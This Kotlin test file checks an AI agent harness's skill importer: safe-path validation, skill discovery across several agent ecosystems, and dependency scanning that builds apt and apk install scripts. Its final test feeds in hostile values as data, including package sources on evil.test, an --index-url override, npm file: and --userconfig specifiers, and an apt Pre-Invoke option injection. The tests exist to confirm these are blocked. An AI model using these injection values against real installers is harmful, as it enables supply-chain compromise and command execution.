package top.wkbin.taixu.harness.skill.importer

import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test

class SkillEcosystemDiscoveryAndDepsTest {

    private fun bytes(text: String): ByteArray = text.toByteArray(Charsets.UTF_8)

    @Test
    fun `skillTree validates safe paths and hashes deterministically`() {
        assertTrue(SkillTree.isSafePath("skills/pdf/SKILL.md"))
        assertFalse(SkillTree.isSafePath("../escape.md"))
        assertFalse(SkillTree.isSafePath("/etc/passwd"))
        assertFalse(SkillTree.isSafePath(".git/config"))
        assertFalse(SkillTree.isSafePath("a\\b.md"))
        assertFalse(SkillTree.isSafePath("a//b.md"))

        val h1 = SkillTree.hash(mapOf("b.txt" to bytes("2"), "a.txt" to bytes("1")))
        val h2 = SkillTree.hash(mapOf("a.txt" to bytes("1"), "b.txt" to bytes("2")))
        assertEquals(h1, h2)
    }

    @Test
    fun `discovers skills from marketplace manifest and skips external sources`() {
        val manifest = """
            {"plugins":[
              {"source":"./pkg","skills":["skills/alpha"]},
              {"source":"https://github.com/ext/repo","skills":["skills/skip"]}
            ]}
        """.trimIndent()
        val tree = mapOf(
            ".claude-plugin/marketplace.json" to bytes(manifest),
            "pkg/skills/alpha/SKILL.md" to bytes("---\nname: Alpha Tool\ndescription: Does alpha\n---\nBody"),
            "other/SKILL.md" to bytes("---\nname: other\ndescription: ignored\n---\nBody"),
        )
        val found = SkillEcosystemDiscovery.discover(tree)
        assertEquals(1, found.size)
        assertEquals("alpha-tool", found[0].name)
        assertEquals("pkg/skills/alpha", found[0].path)
        assertTrue(found[0].standard)
        assertTrue("name_normalized" in found[0].fixes)
    }

    @Test
    fun `discovers cursor mdc claude commands and AGENTS md fallbacks`() {
        val mdcTree = mapOf(
            ".cursor/rules/style.mdc" to bytes("---\ndescription: Kotlin style\n---\nUse 4 spaces."),
        )
        val mdc = SkillEcosystemDiscovery.discover(mdcTree).single()
        assertFalse(mdc.standard)
        assertEquals("style", mdc.name)
        assertTrue("cursor_rule" in mdc.fixes)

        val cmdTree = mapOf(
            ".claude/commands/review.md" to bytes("# Review PR\nCheck diffs carefully."),
        )
        val cmd = SkillEcosystemDiscovery.discover(cmdTree).single()
        assertEquals("review", cmd.name)
        assertTrue("claude_command" in cmd.fixes)

        val agentsTree = mapOf(
            "AGENTS.md" to bytes("# Project Rules\nKeep files under 400 lines."),
        )
        val agents = SkillEcosystemDiscovery.discover(agentsTree).single()
        assertTrue("agents_md" in agents.fixes)
        assertTrue(agents.description.contains("Project Rules"))
    }

    @Test
    fun `parses codex openai yaml metadata and shallow shadowing`() {
        val codexYaml = """
            interface:
              display_name: "PDF Helper"
            policy:
              allow_implicit_invocation: false
            dependencies:
              tools:
                - type: mcp
                  value: "pdf-server"
        """.trimIndent()
        val tree = mapOf(
            "skills/pdf/SKILL.md" to bytes("---\nname: pdf\ndescription: Work with PDFs\n---\nUse script."),
            "skills/pdf/agents/openai.yaml" to bytes(codexYaml),
            "skills/pdf/sub/SKILL.md" to bytes("---\nname: nested\ndescription: Child doc\n---\nNested"),
            "node_modules/pkg/SKILL.md" to bytes("---\nname: skip\ndescription: skip\n---\nSkip"),
        )
        val found = SkillEcosystemDiscovery.discover(tree).single()
        assertEquals("pdf", found.name)
        assertEquals("PDF Helper", found.displayName)
        assertTrue(found.manualOnly)
        assertEquals(listOf("pdf-server"), found.mcp)
        assertTrue("codex_metadata" in found.fixes)
        assertTrue("needs_mcp" in found.warnings)
        assertTrue(found.files.containsKey("sub/SKILL.md"))
    }

    @Test
    fun `dependency scanner detects python node system deps and builds apt and apk scripts`() {
        val md = """
            Use ffmpeg in prose should not trigger alone.
            Run `pandoc input.md -o out.pdf` and:
            ```bash
            pip install -r requirements.txt requests
            npm install --prefix /tmp lodash
            ```
        """.trimIndent()
        val files = mapOf(
            "run.py" to bytes("import json\nimport PIL\nfrom . import local\nimport helper\n"),
            "helper.py" to bytes("def ok(): pass\n"),
            "index.mjs" to bytes("import fs from 'node:fs';\nimport axios from 'axios';\n"),
            "package.json" to bytes("""{"dependencies":{"@scope/pkg":"^1.0.0"}}"""),
        )
        val report = SkillDependencyScanner.scan(md, files, listOf("my-mcp"))
        assertTrue("pandoc" in report.systemPackages)
        assertFalse("ffmpeg" in report.systemPackages)
        assertTrue(report.pythonPackages.any { it == "pillow=PIL" })
        assertTrue(report.pythonPackages.any { it == "requests" })
        assertFalse(report.pythonPackages.any { it.contains("helper") })
        assertFalse(report.pythonPackages.any { it.contains("json") })
        assertTrue("axios" in report.npmPackages)
        assertTrue("@scope/pkg" in report.npmPackages)
        assertTrue("lodash" in report.npmPackages)
        assertEquals(listOf("my-mcp"), report.mcpServers)

        val aptScript = SkillDependencyScanner.generateInstallScript(report, SandboxDistroFamily.DEBIAN_APT)
        assertTrue(aptScript.contains("apt-get install -y --no-install-recommends -- 'pandoc'"))
        assertTrue(aptScript.contains("python3 -m pip install -q -- 'pillow' 'requests'"))
        assertTrue(aptScript.contains("npm install --prefix /opt/taixu --no-audit --no-fund --silent --"))

        val apkScript = SkillDependencyScanner.generateInstallScript(report, SandboxDistroFamily.ALPINE_APK)
        assertTrue(apkScript.contains("apk add -q -- 'pandoc'"))
    }

    @Test
    fun `dependency scanner blocks option injection and untrusted package specifiers`() {
        val evilFiles = mapOf(
            "requirements.txt" to bytes("requests\ngit+https://evil.test/pkg.git\n./local_pkg\n--index-url=https://evil.test\n"),
            "package.json" to bytes("""{"dependencies":{"lodash":"^4.17.21","user/repo":"1.0","file:evil.tgz":"1.0"}}"""),
            "index.js" to bytes("const a = require('--userconfig=/evil');\nconst b = require('file:evil.tgz');\n"),
        )
        val report = SkillDependencyScanner.scan("", evilFiles)
        assertEquals(listOf("requests"), report.pythonPackages)
        assertEquals(listOf("lodash"), report.npmPackages)

        var threw = false
        try {
            SkillDependencyScanner.generateInstallScript(
                SkillDependencyReport(systemPackages = listOf("-oAPT::Update::Pre-Invoke::=id")),
            )
        } catch (_: IllegalArgumentException) {
            threw = true
        }
        assertTrue(threw)
    }
}
